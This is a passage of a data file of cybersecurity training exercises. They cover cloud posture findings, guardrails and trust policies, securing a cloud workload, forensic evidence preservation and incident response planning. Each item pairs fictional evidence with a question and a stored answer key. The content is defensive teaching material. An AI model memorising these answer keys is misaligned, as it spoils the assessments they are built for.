          "FAIL aws_s3_bucket.reports: acl = \"public-read\"\nFAIL aws_security_group_rule.admin: ingress port 22 from 0.0.0.0/0\nFAIL aws_db_instance.orders: storage_encrypted = false\nFAIL aws_iam_policy.deploy: Action \"*\" on Resource \"*\"\nPASS aws_s3_bucket_versioning.reports\nNote: the build pipeline currently prints these results but does not stop the deployment.",
      },
      {
        id: "trusts",
        title: "Cross-account trust list for account 111122223333",
        kind: "table",
        body:
          "Role | Who may assume it | Condition | Notes\nvendor-monitoring | A monitoring vendor's account | Unique external ID per customer | Contract active\nlegacy-migration | A migration vendor's account | None | Project finished 14 months ago\nshared-tools | Any principal (\"*\") | None | Nobody knows who created it\nlog-writer | The logging service | aws:SourceArn and aws:SourceAccount set | Writes to the central log bucket",
      },
    ],
    parts: [
      {
        id: "rank",
        kind: "single",
        lesson: 1,
        prompt: "Which posture finding should be fixed first, and why?",
        options: [
          { id: "a", label: "orders-db: it is public, holds customer data and is reachable from a role with admin rights, so the combined attack path is the most serious." },
          { id: "b", label: "test-samples: any public storage bucket is always the top finding." },
          { id: "c", label: "scratch-vm-02: the missing owner tag, because every finding needs an owner before anything else." },
          { id: "d", label: "build-user: the oldest finding is always the worst." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: findings need context to be ranked. A public bucket with test data is lower risk than a public database holding customer data that a high-privilege role can reach. Good tools show the attack path, not just single findings.",
      },
      {
        id: "types",
        kind: "table",
        lesson: 3,
        prompt: "Classify each control as preventive, detective or proactive.",
        columns: ["Control", "Type"],
        rows: [
          { id: "deny", label: "An Azure Policy Deny that blocks public storage when the request is made", cells: [{ id: "deny", column: "Type" }] },
          { id: "cspm", label: "A posture tool that reports an open database after it has been deployed", cells: [{ id: "cspm", column: "Type" }] },
          { id: "iac", label: "A scan of the template in the pipeline before anything is deployed", cells: [{ id: "iac", column: "Type" }] },
          { id: "audit", label: "An Azure Policy with the Audit effect that records non-compliance", cells: [{ id: "audit", column: "Type" }] },
        ],
        options: [
          { id: "preventive", label: "Preventive" },
          { id: "detective", label: "Detective" },
          { id: "proactive", label: "Proactive" },
          { id: "manual", label: "A manual review only" },
        ],
        answer: { deny: "preventive", cspm: "detective", iac: "proactive", audit: "detective" },
        explanation:
          "Lesson 3: preventive guardrails stop an action (SCPs, Deny), detective guardrails report it (Config rules, Audit, posture tools) and proactive guardrails check a template before deployment.",
      },
      {
        id: "tools",
        kind: "table",
        lesson: 2,
        prompt: "Match each guardrail to the policy tool that fits it.",
        columns: ["Guardrail", "Tool"],
        rows: [
          { id: "trail", label: "Nobody in the member AWS accounts can stop the audit trail or leave the organisation", cells: [{ id: "trail", column: "Tool" }] },
          { id: "plan", label: "A Terraform plan that opens SSH to the world fails the pipeline", cells: [{ id: "plan", column: "Tool" }] },
          { id: "region", label: "Azure resources may be created only in approved regions", cells: [{ id: "region", column: "Tool" }] },
          { id: "diag", label: "Azure resources missing diagnostic logs get them created automatically", cells: [{ id: "diag", column: "Tool" }] },
        ],
        options: [
          { id: "scp", label: "An AWS service control policy (SCP)" },
          { id: "rego", label: "An Open Policy Agent rule in Rego, run with Conftest" },
          { id: "deny", label: "An Azure Policy with the Deny effect" },
          { id: "dine", label: "An Azure Policy with the DeployIfNotExists effect" },
          { id: "tag", label: "A reminder email to the teams" },
        ],
        answer: { trail: "scp", plan: "rego", region: "deny", diag: "dine" },
        explanation:
          "Lesson 2: SCPs set the maximum permissions for member accounts, Rego rules check JSON such as a Terraform plan, Azure Policy Deny blocks requests and DeployIfNotExists creates a missing setting.",
      },
      {
        id: "scp",
        kind: "single",
        lesson: 2,
        prompt: "A team lead says the new SCP \"gives developers access to storage\". What is the accurate answer?",
        options: [
          { id: "a", label: "An SCP grants nothing. It limits the maximum permissions of accounts, and identities still need their own allow permissions." },
          { id: "b", label: "That is right: an SCP allows whatever it lists." },
          { id: "c", label: "An SCP applies to the management account too, so it can lock the administrators out." },
          { id: "d", label: "An SCP can be overridden by any account administrator who needs the action." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: SCPs set the maximum permissions and do not grant any. If an SCP denies an action, no account administrator can allow it. They do not apply to the management account.",
      },
      {
        id: "rollout",
        kind: "order",
        lesson: 2,
        prompt: "Put the safe rollout of a new Deny guardrail in order.",
        items: [
          { id: "deny", label: "Switch the effect to Deny, with an exemption process" },
          { id: "review", label: "Read the compliance report and see what would break" },
          { id: "write", label: "Write the rule as code and review it in version control" },
          { id: "audit", label: "Apply it with the Audit effect first" },
        ],
        answer: ["write", "audit", "review", "deny"],
        explanation:
          "Lesson 2: write the policy as reviewed code, test it with Audit, read the report, then move to Deny. Denying on day one stops legitimate work and creates pressure to remove the policy, so exceptions need an owner and an end date.",
      },
      {
        id: "baseline",
        kind: "multi",
        lesson: 3,
        prompt: "Which items belong in the landing zone baseline for each new account? Choose all that apply.",
        options: [
          { id: "logs", label: "Logs flow to a central logging account that member accounts can write to but not change" },
          { id: "idp", label: "Administrators sign in through the organisation's identity provider, not local users with long-lived keys" },
          { id: "network", label: "No public subnets until a request is approved" },
          { id: "tags", label: "Tag and budget rules, so unknown resources stand out" },
          { id: "owner", label: "An owner role for every team on its own account, as the only control besides guardrails" },
          { id: "sandbox", label: "An unguarded sandbox that is connected to the corporate network" },
        ],
        answer: ["logs", "idp", "network", "tags"],
        explanation:
          "Lesson 3: the baseline includes central logging, identity-provider sign-in, a network with no public access by default and tag and budget rules. Giving every team an owner role relies on guardrails alone, and an unguarded sandbox on the corporate network is a named mistake.",
      },
      {
        id: "fixes",
        kind: "table",
        lesson: 4,
        prompt: "Pick the fix for each failed check in the template scan.",
        columns: ["Failed check", "Fix"],
        rows: [
          { id: "bucket", label: "aws_s3_bucket.reports has acl = \"public-read\"", cells: [{ id: "bucket", column: "Fix" }] },
          { id: "ssh", label: "aws_security_group_rule.admin allows port 22 from 0.0.0.0/0", cells: [{ id: "ssh", column: "Fix" }] },
          { id: "db", label: "aws_db_instance.orders has storage_encrypted = false", cells: [{ id: "db", column: "Fix" }] },
          { id: "iam", label: "aws_iam_policy.deploy allows Action \"*\" on Resource \"*\"", cells: [{ id: "iam", column: "Fix" }] },
        ],
        options: [
          { id: "private", label: "Make the bucket private and block public access, encrypt it and enable versioning" },
          { id: "range", label: "Allow port 22 only from the administration range, or remove the rule and use the organisation's approved admin access" },
          { id: "encrypt", label: "Turn on storage encryption" },
          { id: "scope", label: "List only the actions and resources the deployment needs" },
          { id: "suppress", label: "Add a comment that suppresses the check, with no explanation" },
        ],
        answer: { bucket: "private", ssh: "range", db: "encrypt", iam: "scope" },
        explanation:
          "Lesson 4: IaC scanning finds public storage, open security groups, missing encryption and wildcard permissions before deployment, and each has a specific fix. A suppression needs a reason and regular review; it is not a fix.",
      },
      {
        id: "gate",
        kind: "multi",
        lesson: 4,
        prompt: "The pipeline prints the scan results but does not stop the deployment. Which changes fix that? Choose all that apply.",
        options: [
          { id: "fail", label: "Make the pipeline fail on high-severity findings, for example with a non-zero exit code" },
          { id: "pr", label: "Also scan in the pull request for fast feedback" },
          { id: "plan", label: "Scan the Terraform plan as well as the code, because the plan shows the values that will really be used" },
          { id: "drift", label: "Keep a posture tool, because a resource can still be changed in the console after deployment" },
          { id: "global", label: "Turn off the noisy checks for every team" },
          { id: "manual", label: "Let teams deploy by hand when the pipeline blocks them" },
        ],
        answer: ["fail", "pr", "plan", "drift"],
        explanation:
          "Lesson 4: a check that can be skipped is a suggestion. Scan in the pull request and as an enforced pipeline gate, scan the plan, and keep detective controls for drift. Suppressing checks globally or deploying by hand bypasses the controls.",
      },
      {
        id: "extid",
        kind: "single",
        lesson: 5,
        prompt: "The vendor-monitoring role works for several of the vendor's customers. What stops another customer tricking the vendor into using your role?",
        options: [
          { id: "a", label: "A condition in the trust policy that requires an external ID that is unique to your account (sts:ExternalId)." },
          { id: "b", label: "Keeping the role's name secret." },
          { id: "c", label: "Using the same external ID for every customer, so the vendor only has one to remember." },
          { id: "d", label: "Treating the external ID as a password and giving the role administrator rights." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: an external ID unique per customer defends against the confused deputy problem. It is not a password, so the role's permissions must still follow least privilege.",
      },
      {
        id: "trustreview",
        kind: "multi",
        lesson: 5,
        prompt: "Which trusts in the list need action before launch? Choose all that apply.",
        options: [
          { id: "legacy", label: "legacy-migration: a finished project's vendor trust with no condition" },
          { id: "shared", label: "shared-tools: trusts any principal (\"*\") with no condition" },
          { id: "vendor", label: "vendor-monitoring: an active vendor with a unique external ID" },
          { id: "logwriter", label: "log-writer: the logging service limited by aws:SourceArn and aws:SourceAccount" },
        ],
        answer: ["legacy", "shared"],
        explanation:
          "Lesson 5: remove trusts for finished projects and former vendors, and never trust a wildcard principal. A vendor with a unique external ID and a service limited by SourceArn and SourceAccount follow the recommended patterns, so they need review, not removal.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "cloud-security-fundamentals",
    slug: "secure-a-first-cloud-workload",
    ticket: {
      id: "REQ-4051",
      title: "Secure a First Cloud Workload",
      priority: "Normal",
      from: "Helen Cho, Managing Director",
      request:
        "We are moving the web app to the cloud. Explain what is our job versus the provider's and list the first settings to lock down.",
      requirements: [
        "Use the evidence on this page: Helen's note, the architecture, the first-week review and the instance details.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Helen's note",
        kind: "email",
        body:
          "Subject: Moving the web app to the cloud\n\nHi,\nWe are moving the customer web app next month. Our developer says the cloud provider handles security, so we can skip our own checks. I would like a plain list of who is responsible for what, and the first settings to lock down before launch. All addresses below are examples.\nThanks, Helen",
      },
      {
        id: "architecture",
        title: "Planned architecture",
        kind: "table",
        body:
          "Component | Service type | Detail\nWeb servers | Virtual machines (IaaS) | Run the app on a Linux image\nDatabase | Managed database (PaaS) | Customer records\nUploads | Object storage | Customer invoices, bucket example-invoices\nStaff email | SaaS | Not part of this move",
      },
      {
        id: "review",
        title: "First-week review of the test account",
        kind: "table",
        body:
          "Check | Result\nStorage public access | Not blocked on bucket example-invoices\nSecurity group on the web servers | SSH (22) allowed from 0.0.0.0/0\nDatabase | In a public subnet, reachable from the internet\nRoot and admin accounts | No MFA\nAudit logging | Off\nAccess keys | One long-lived admin key in the deployment script",
      },
      {
        id: "instance",
        title: "Web server role and metadata service",
        kind: "note",
        body:
          "The web servers' role can read and write all storage and manage all databases (permissions are *). The metadata service accepts simple requests without a token. The app has a page that fetches a web address typed by the user.",
      },
    ],
    parts: [
      {
        id: "responsibility",
        kind: "table",
        lesson: 1,
        prompt: "Who is responsible for each task in this plan? Pick one answer for every cell.",
        columns: ["Responsible"],
        rows: [
          { id: "hardware", label: "Physical data centre and the virtualisation layer", cells: [{ id: "hardware", column: "Responsible" }] },
          { id: "ospatch", label: "Patching the operating system on the web server virtual machines (IaaS)", cells: [{ id: "ospatch", column: "Responsible" }] },
          { id: "dbos", label: "Patching the database engine's operating system (managed PaaS database)", cells: [{ id: "dbos", column: "Responsible" }] },
          { id: "access", label: "Deciding who in the company can read the invoices bucket", cells: [{ id: "access", column: "Responsible" }] },
        ],
        options: [
          { id: "provider", label: "The provider" },
          { id: "us", label: "Us, the customer" },
          { id: "both", label: "Nobody; it is automatic" },
          { id: "shared", label: "A third-party auditor" },
        ],
        answer: { hardware: "provider", ospatch: "us", dbos: "provider", access: "us" },
        explanation:
          "Lesson 1: the provider secures the cloud itself, you secure what you put in it. With IaaS you patch the OS, with PaaS the provider handles the OS and runtime, and data, identity and access are always the customer's.",
      },
      {
        id: "myth",
        kind: "single",
        lesson: 1,
        prompt: "Helen's developer says the provider handles security, so checks can be skipped. What is the accurate answer?",
        options: [
          { id: "a", label: "The provider secures the platform, but data, identities and configuration are ours, and most cloud breaches come from mistakes there." },
          { id: "b", label: "Correct, the provider also backs up and configures our resources by default." },
          { id: "c", label: "Correct for IaaS but not for SaaS." },
          { id: "d", label: "Incorrect, because providers do not secure anything." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the model splits security duties. Assuming the cloud is secure, or that the provider backs up your data by default, are the common mistakes.",
      },
      {
        id: "misconfig",
        kind: "multi",
        lesson: 2,
        prompt: "Which findings in the first-week review are misconfigurations that must be fixed before launch? Pick all that apply.",
        options: [
          { id: "public", label: "Storage public access not blocked on the invoices bucket" },
          { id: "ssh", label: "SSH allowed from 0.0.0.0/0" },
          { id: "mfa", label: "No MFA on the root and admin accounts" },
          { id: "log", label: "Audit logging off" },
          { id: "key", label: "A long-lived admin access key placed in the deployment script" },
          { id: "tls", label: "The managed database being a PaaS service" },
        ],
        answer: ["public", "ssh", "mfa", "log", "key"],
        explanation:
          "Lesson 2: exposed storage, open management ports, missing MFA, missing logging and long-lived keys are all common misconfigurations. Using a managed database is not a misconfiguration.",
      },
      {
        id: "network",
        kind: "multi",
        lesson: 3,
        prompt: "Which changes secure the network and the storage? Pick all that apply.",
        options: [
          { id: "subnet", label: "Move the database to a private subnet with no route from the internet" },
          { id: "mgmt", label: "Remove the open SSH rule; use a VPN, a bastion host or the provider's managed access service" },
          { id: "block", label: "Block public access on the bucket, grant access through roles, and turn on versioning and encryption" },
          { id: "tls", label: "Require TLS and enable storage access and network flow logging" },
          { id: "flat", label: "Put everything in one flat public subnet to keep it simple" },
          { id: "perm", label: "Share the invoices with a permanent public link" },
        ],
        answer: ["subnet", "mgmt", "block", "tls"],
        explanation:
          "Lesson 3: segment, restrict and encrypt. Keep the database private, never expose management ports to the whole internet, block public storage access and log access. A flat public network and permanent public links remove those protections.",
      },
      {
        id: "benchmark",
        kind: "multi",
        lesson: 4,
        prompt: "How should the company check its settings continuously? Pick all that apply.",
        options: [
          { id: "cis", label: "Pick one benchmark, such as a CIS Benchmark for the cloud used, and record exceptions with an owner and an expiry date" },
          { id: "cspm", label: "Run a CSPM tool and triage by risk, fixing public exposure of sensitive data first" },
          { id: "lz", label: "Build new accounts from a landing zone with separate production and development accounts, central logging and guardrails" },
          { id: "code", label: "Use policy as code to flag or block bad settings, such as an unencrypted disk" },
          { id: "score", label: "Chase a 100% score even if a critical exposure waits for later" },
          { id: "ignore", label: "Turn the scanner on and review the results once a year" },
        ],
        answer: ["cis", "cspm", "lz", "code"],
        explanation:
          "Lesson 4: benchmarks say what good looks like, CSPM checks it and triage ranks the findings. Landing zones and policy as code stop each team inventing its own settings. A score is not the goal and a scanner nobody reads is useless.",
      },
      {
        id: "threats",
        kind: "multi",
        lesson: 5,
        prompt: "Which events should alert the security team in the new account? Pick all that apply.",
        options: [
          { id: "nomfa", label: "A console sign-in without MFA" },
          { id: "keys", label: "An access key being created" },
          { id: "logging", label: "Audit logging being disabled" },
          { id: "cost", label: "A sudden cost spike or new regions being used" },
          { id: "backup", label: "The nightly scheduled backup finishing normally" },
          { id: "patch", label: "The provider's routine maintenance of its data centres" },
        ],
        answer: ["nomfa", "keys", "logging", "cost"],
        explanation:
          "Lesson 5: identity is the new perimeter, so watch sign-ins without MFA, new keys and disabled logging. A cost spike is often the first sign of misuse such as cryptojacking.",
      },
      {
        id: "imds",
        kind: "multi",
        lesson: 6,
        prompt: "The web role has * permissions, the metadata service answers simple requests and one page fetches a web address typed by the user. What should you do? Pick all that apply.",
        options: [
          { id: "v2", label: "Require IMDSv2 on the instances so a token is needed, and test that an old-style request is refused" },
          { id: "least", label: "Reduce the role to only the access the application needs, to limit the blast radius" },
          { id: "ssrf", label: "Fix the page that fetches addresses typed by users, because that kind of flaw (SSRF) can reach the metadata service" },
          { id: "account", label: "Turn on the account-level public access block and object-level logging for the invoices bucket" },
          { id: "tags", label: "Store the database password in instance tags so the app can find it" },
          { id: "one", label: "Fix the one bucket and skip the account-level setting" },
        ],
        answer: ["v2", "least", "ssrf", "account"],
        explanation:
          "Lesson 6: an SSRF flaw plus an open metadata service hands out the role's credentials, and a role with * permissions makes it a full compromise. Require IMDSv2, narrow the role and set the account-level block. Secrets in tags can be read by anything with metadata access.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "digital-forensics-basics",
    slug: "preserve-evidence-from-a-laptop",
    ticket: {
      id: "INC-4057",
      title: "Preserve Evidence from a Laptop",
      priority: "High",
      from: "Dana Whitfield, HR Manager",
      request:
        "A laptop may be linked to a data leak. Collect evidence correctly so it can be used if needed. You are the first responder: preserve the scene, record custody, plan the capture and verify the copies.",
      requirements: [
        "Use the evidence on this page: Dana's note, the scene notes, the custody log and the hash record.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Dana's note",
        kind: "email",
        body:
          "Subject: Laptop EC-LT-0317\n\nHi,\nA customer list appeared on a competitor's website and our logs point to Sam Okafor's laptop. It is on his desk, switched on, and I am meeting him at 2 p.m. IT offered to log in and have a quick look through his files first. I may need this for a disciplinary hearing, so I want it done properly. Please tell me what to do and what to hand over.\nThanks, Dana",
      },
      {
        id: "scene",
        title: "Scene notes (at 10:05 UTC)",
        kind: "note",
        body:
          "Item: laptop, asset EC-LT-0317, desk 4B\nState: powered on, screen locked, connected to Wi-Fi, one USB drive plugged in\nDisk: full-disk encryption (BitLocker) is enabled; the recovery key is stored in the company directory\nAuthority: written request from HR Manager, approved by the legal counsel\nForensic lead: Ravi Menon, on site at 11:00",
      },
      {
        id: "custody",
        title: "Custody log (draft)",
        kind: "table",
        body:
          "Date/time (UTC) | From | To | Reason | Signatures\n2026-12-17 10:22 | A. Analyst | Evidence safe | Secure storage | AA / RK\n2026-12-17 14:00 | Evidence safe | IT manager | Borrowed to check email | none\n2026-12-18 09:00 | Evidence safe | F. Examiner | Disk imaging | RK / FE",
      },
      {
        id: "hashes",
        title: "Hash record",
        kind: "log",
        body:
          "source drive (at acquisition)  sha256 9f2c...e41a\nimage disk.dd (at acquisition)  sha256 9f2c...e41a\nimage disk.dd (re-checked 2026-12-18 09:40)  sha256 71b8...03cd\ncollection.zip (triage)  md5 only: 4e1d...9b20",
      },
    ],
    parts: [
      {
        id: "goal",
        kind: "single",
        lesson: 1,
        prompt: "IT offers to log in and browse Sam's files first. What should you do?",
        options: [
          { id: "a", label: "Let them look, but only at folders that seem relevant." },
          { id: "b", label: "Do not touch the original: confirm authority, write down what you are trying to establish, and preserve the device for a forensic examiner." },
          { id: "c", label: "Restart the laptop so it can be searched with a clean session." },
          { id: "d", label: "Ask Sam to open the files himself so nothing is blamed on IT." },
        ],
        answer: "b",
        explanation:
          "Lesson 1: browsing the original changes timestamps and weakens the evidence. Good practice is to minimise changes, document every action, keep a verifiable copy and make the work repeatable, after checking authority and scope.",
      },
      {
        id: "authority",
        kind: "multi",
        lesson: 1,
        prompt: "Which of these should be settled and written down before anyone touches the device? Choose all that apply.",
        options: [
          { id: "who", label: "Who asked for the work, and under what authority" },
          { id: "what", label: "What the examination is meant to establish" },
          { id: "privacy", label: "That policy and privacy rules allow the examination of an employee's device" },
          { id: "guess", label: "Which employee you think is guilty" },
        ],
        answer: ["who", "what", "privacy"],
        explanation:
          "Lesson 1: write down who asked, under what authority and what you are trying to establish, and check that policy and the law allow it. Deciding on a culprit first is a listed mistake: drawing conclusions early and looking only for proof of them.",
      },
      {
        id: "volatility",
        kind: "order",
        lesson: 2,
        prompt: "The laptop is on. Order the evidence to collect from most to least volatile.",
        items: [
          { id: "cloud", label: "Cloud and remote audit logs" },
          { id: "disk", label: "Disk image" },
          { id: "ram", label: "Memory (RAM)" },
          { id: "net", label: "Network connections and running processes" },
        ],
        answer: ["ram", "net", "disk", "cloud"],
        explanation:
          "Lesson 2: the order of volatility runs memory, then network state and processes, then disk, then remote logs. Remote logs last longest, but they rotate on a schedule so they still need requesting.",
      },
      {
        id: "scene-actions",
        kind: "table",
        lesson: 2,
        prompt: "Decide how to handle the laptop at the scene.",
        columns: ["Action", "Decision"],
        rows: [
          { id: "power", label: "Shut the laptop down properly so it stays safe", cells: [{ id: "power", column: "Decision" }] },
          { id: "network", label: "Disconnect Wi-Fi and Ethernet so it cannot be wiped remotely", cells: [{ id: "network", column: "Decision" }] },
          { id: "usb", label: "Plug in your own USB drive to copy the files across", cells: [{ id: "usb", column: "Decision" }] },
          { id: "photo", label: "Photograph the screen, ports and serial label and note the time", cells: [{ id: "photo", column: "Decision" }] },
        ],
        options: [
          { id: "do", label: "Do this" },
          { id: "dont", label: "Do not do this" },
          { id: "later", label: "Do this only after the examiner has imaged it" },
          { id: "ask", label: "Ask Sam first" },
        ],
        answer: { power: "dont", network: "do", usb: "dont", photo: "do" },
        explanation:
          "Lesson 2: shutting down loses RAM, and your own USB drive changes the device and may carry malware. Disconnecting the network, not powering off, stops remote wiping, and photographs and a time check record the state as found.",
      },
      {
        id: "custody-gaps",
        kind: "multi",
        lesson: 3,
        prompt: "Which problems in the draft custody log would let someone doubt the evidence? Choose all that apply.",
        options: [
          { id: "borrow", label: "The IT manager borrowed the laptop for a day with no signatures" },
          { id: "seal", label: "No seal number or evidence identifier is recorded" },
          { id: "storage", label: "The laptop is stored in the evidence safe between transfers" },
          { id: "reason", label: "Each transfer states a reason" },
        ],
        answer: ["borrow", "seal"],
        explanation:
          "Lesson 3: any handover not on the form breaks the chain, and each item needs a unique identifier and a recorded seal number. Locked storage and a stated reason for each transfer are what a good log contains.",
      },
      {
        id: "plan",
        kind: "table",
        lesson: 4,
        prompt: "Plan the acquisition: choose the right action for each situation.",
        columns: ["Situation", "Action"],
        rows: [
          { id: "enc", label: "The disk is BitLocker-encrypted and the laptop is on", cells: [{ id: "enc", column: "Action" }] },
          { id: "mem", label: "Capturing RAM from the running laptop", cells: [{ id: "mem", column: "Action" }] },
          { id: "disk", label: "Copying the removed drive", cells: [{ id: "disk", column: "Action" }] },
          { id: "dest", label: "Choosing where to save the image", cells: [{ id: "dest", column: "Action" }] },
        ],
        options: [
          { id: "live", label: "Capture live data first, and check where the recovery key is held" },
          { id: "trusted", label: "Run a trusted tool from write-protected media and record its name and version" },
          { id: "wb", label: "Image it bit for bit through a write blocker, once" },
          { id: "clean", label: "A separate, clean drive that is large enough" },
          { id: "suspect", label: "The suspect's own laptop disk" },
        ],
        answer: { enc: "live", mem: "trusted", disk: "wb", dest: "clean" },
        explanation:
          "Lesson 4: encryption is a main reason to capture live data first and to find the recovery key. Memory tools change RAM a little, so document them and run them from trusted media. Image the original once through a write blocker, to a separate clean drive, never to the suspect's disk.",
      },
      {
        id: "hashcheck",
        kind: "multi",
        lesson: 5,
        prompt: "Read the hash record. Which conclusions are correct? Choose all that apply.",
        options: [
          { id: "match", label: "At acquisition the image matched the source drive" },
          { id: "mismatch", label: "The 09:40 re-check does not match, so stop using that copy, keep both items and tell the forensic lead" },
          { id: "md5", label: "The triage collection needs a SHA-256 hash, because an MD5 alone is weak" },
          { id: "proof", label: "A matching hash proves Sam leaked the list" },
        ],
        answer: ["match", "mismatch", "md5"],
        explanation:
          "Lesson 5: matching hashes show a faithful copy, and a later mismatch means stop, record it and report it. MD5 alone is not strong proof, so add SHA-256. Hashes prove integrity, not who did something.",
      },
      {
        id: "method",
        kind: "single",
        lesson: 6,
        prompt: "Dana may use this in a disciplinary hearing, and this is the key device. Which collection method fits?",
        options: [
          { id: "a", label: "Triage collection only, and report the laptop as clean if nothing is found." },
          { id: "b", label: "Wipe and reinstall it so it is safe to reissue, then triage." },
          { id: "c", label: "A full image of the device, with memory captured first, involving legal counsel and noting what any triage did not cover." },
          { id: "d", label: "Ask Sam to copy his documents to a shared folder." },
        ],
        answer: "c",
        explanation:
          "Lesson 6: if the evidence may be used in a legal or disciplinary case, lean towards a full image of the key devices and involve legal counsel early. Triage is partial, and a clean result does not prove a machine is clean. Never wipe before the imaging decision is made.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "the-incident-response-lifecycle",
    slug: "write-the-incident-response-plan",
    ticket: {
      id: "REQ-4055",
      title: "Write the Incident Response Plan",
      priority: "High",
      from: "Helen Cho, Managing Director",
      request:
        "We have no written plan for a security incident. Write one with clear roles, steps and contacts. You will build the plan's key decisions here, then test it on paper against a scenario.",
      requirements: [
        "Use the evidence on this page: Helen's note, the draft plan outline and the paper-test scenario.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Helen's note",
        kind: "email",
        body:
          "Subject: We need an incident plan\n\nHi,\nLast month a colleague's mailbox sent spam to our customers and nobody knew who should decide what to do. Our insurer now asks whether we have a written plan. I do not want a 60-page document nobody reads. Please write one that the IT lead, me and the office manager can use at night, and test it before we rely on it.\nThanks, Helen",
      },
      {
        id: "outline",
        title: "Draft plan outline (Northwind Dental Group)",
        kind: "note",
        body:
          "Contacts (stored on the shared drive, file contacts.xlsx):\n  IT lead: Omar Reyes (backup: none named)\n  Managing director: Helen Cho\n  Legal counsel: Priya Nair (office hours only)\n  Insurer helpline: on the policy PDF\nChat: team messaging app, same company tenant\nSeverity levels: \"serious\" and \"not serious\"\nReview date: none\nPlan owner: none\nPlan cites: NIST SP 800-61 Rev. 2 (2012)",
      },
      {
        id: "levels",
        title: "Severity table to complete",
        kind: "table",
        body:
          "Level | First response | Who is told\nLow | Next business day | IT lead\nMedium | Within 4 hours | IT lead, security\nHigh | Within 1 hour | Commander, legal, managing director\nCritical | Immediately | Whole response team, board",
      },
      {
        id: "scenario",
        title: "Paper-test scenario",
        kind: "log",
        body:
          "23:40  Receptionist phones the IT lead: files on the shared drive have strange names and a note on every screen.\n23:42  IT lead cannot open the shared contacts.xlsx because the file server is the affected machine.\n23:50  Team chat is working but IT lead says the attacker may be reading it.\n00:05  Reception booking system shows 1,400 patient records on the same server.",
      },
    ],
    parts: [
      {
        id: "definition",
        kind: "single",
        lesson: 1,
        prompt: "Which sentence is the best definition of an incident for the plan, so staff do not have to guess?",
        options: [
          { id: "a", label: "Any alert from any security tool." },
          { id: "b", label: "An event, or set of events, that actually or potentially harms the confidentiality, integrity or availability of information or systems, or breaks security policy, and needs a coordinated response." },
          { id: "c", label: "Only an event where data has already been stolen." },
          { id: "d", label: "Anything the IT lead decides is serious." },
        ],
        answer: "b",
        explanation:
          "Lesson 1: an event is any observable occurrence and most are harmless; an incident is one that harms or threatens confidentiality, integrity or availability or breaks policy. Defining it as every alert buries the team, and waiting for a confirmed breach means acting too late.",
      },
      {
        id: "triage",
        kind: "table",
        lesson: 1,
        prompt: "Triage each item: is it an event to watch, or an incident to declare?",
        columns: ["Item", "Decision"],
        rows: [
          { id: "block", label: "The firewall blocked 300 connection attempts from one outside address overnight", cells: [{ id: "block", column: "Decision" }] },
          { id: "spam", label: "A colleague's mailbox is sending spam to customers", cells: [{ id: "spam", column: "Decision" }] },
          { id: "login", label: "A single failed login for a user who then signed in correctly", cells: [{ id: "login", column: "Decision" }] },
          { id: "laptop", label: "A laptop holding patient data was left on a train", cells: [{ id: "laptop", column: "Decision" }] },
        ],
        options: [
          { id: "watch", label: "Event: watch" },
          { id: "declare", label: "Incident: declare" },
          { id: "close", label: "False alarm: close and delete the record" },
          { id: "board", label: "Critical: call the board at once" },
        ],
        answer: { block: "watch", spam: "declare", login: "watch", laptop: "declare" },
        explanation:
          "Lesson 1: blocked probes and a single failed login are ordinary events. A phished account sending spam and a lost laptop with customer data both put confidentiality or integrity at risk, so declaring starts the plan, the clock and the record.",
      },
      {
        id: "lifecycle",
        kind: "order",
        lesson: 2,
        prompt: "Put the lifecycle phases of the plan in order, as NIST SP 800-61 Rev. 2 describes them.",
        items: [
          { id: "post", label: "Post-incident activity (lessons learned)" },
          { id: "prep", label: "Preparation" },
          { id: "contain", label: "Containment, eradication and recovery" },
          { id: "detect", label: "Detection and analysis" },
        ],
        answer: ["prep", "detect", "contain", "post"],
        explanation:
          "Lesson 2: preparation comes first, then detection and analysis, then containment, eradication and recovery, then post-incident activity, which feeds back into preparation so the lifecycle is a cycle.",
      },
      {
        id: "roles",
        kind: "table",
        lesson: 3,
        prompt: "Assign each task in the plan to the right role.",
        columns: ["Task", "Role"],
        rows: [
          { id: "decide", label: "Decide whether to shut the file server down, and keep order", cells: [{ id: "decide", column: "Role" }] },
          { id: "tell", label: "Write the status update for patients and staff and speak to the press", cells: [{ id: "tell", column: "Role" }] },
          { id: "restore", label: "Isolate machines and restore systems from backup", cells: [{ id: "restore", column: "Role" }] },
          { id: "law", label: "Advise on notification duties for patient data", cells: [{ id: "law", column: "Role" }] },
        ],
        options: [
          { id: "commander", label: "Incident commander" },
          { id: "comms", label: "Communications lead" },
          { id: "it", label: "IT or systems lead" },
          { id: "legal", label: "Legal and privacy adviser" },
        ],
        answer: { decide: "commander", tell: "comms", restore: "it", law: "legal" },
        explanation:
          "Lesson 3: the commander makes decisions and keeps order, the communications lead handles staff, customers and the press, the IT lead carries out containment and recovery, and legal and privacy advisers cover notification duties. One person can hold several roles, but each role is named.",
      },
      {
        id: "outline-fixes",
        kind: "multi",
        lesson: 3,
        prompt: "Which problems in Helen's draft outline should the plan fix? Choose all that apply.",
        options: [
          { id: "backup", label: "Only one person is named for the IT lead role and there is no backup" },
          { id: "offline", label: "The contact list lives only on the shared drive, so it is lost when the file server is down" },
          { id: "oob", label: "The only communication channel is team chat in the company tenant, with no out-of-band option" },
          { id: "legal", label: "The legal contact is reachable only in office hours" },
          { id: "title", label: "The plan lists the managing director as a contact" },
        ],
        answer: ["backup", "offline", "oob", "legal"],
        explanation:
          "Lesson 3: name a backup for every role, keep a printed or offline copy of the contact list, plan an out-of-band channel in case chat or email is compromised, and list contacts reachable out of hours. Listing the managing director is exactly what a contact list should do.",
      },
      {
        id: "severity",
        kind: "table",
        lesson: 4,
        prompt: "Rate each incident with the severity table, based on impact, scope and urgency.",
        columns: ["Incident", "Level"],
        rows: [
          { id: "click", label: "One user clicked a phishing link; the account shows no sign of compromise", cells: [{ id: "click", column: "Level" }] },
